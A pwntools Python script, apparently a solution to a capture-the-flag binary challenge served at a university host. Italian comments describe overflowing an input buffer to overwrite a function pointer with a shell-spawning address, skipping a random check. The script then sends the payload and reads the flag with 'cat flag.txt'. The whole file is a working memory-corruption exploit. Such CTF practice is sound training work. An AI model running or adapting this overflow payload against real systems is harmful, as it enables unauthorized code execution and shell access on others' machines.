#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template java
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'java')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    if args.REMOTE:
        return remote("cyberchallenge.diag.uniroma1.it", 5009)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:      Partial RELRO
# Stack:      No canary found
# NX:         NX enabled
# PIE:        No PIE (0x400000)
# Stripped:   No

# Sovrascrivo "func" che viene chiamato solo se diverso da 0 con l'indirizzo di una istruzione di una funzione che spawna una shell (in teoria la spawnerebbe solo se una chiamata a rand ritornasse un  certo numero ma chiamando direttamente l'indirizzo dell'istruzione che mi interessa salto questo controllo)

win_addr = 0x000000000400822

offset = (8*4)     # Input[8] + 3 QWORD = 8*4

input = b"java"     # Per saltare la sovrascrittura di func

io = start()

print(io.recvuntil(b"Enter your favourite programming language: ").decode())

payload = flat(
    input,
    b'A' * (offset - len(input)),
    win_addr
)


io.sendline(payload)

print(io.recvuntil(b"Just another Java noob...").decode())

io.recvline()

io.sendline(b"cat flag.txt")

print(io.recvline().decode())


io.close()

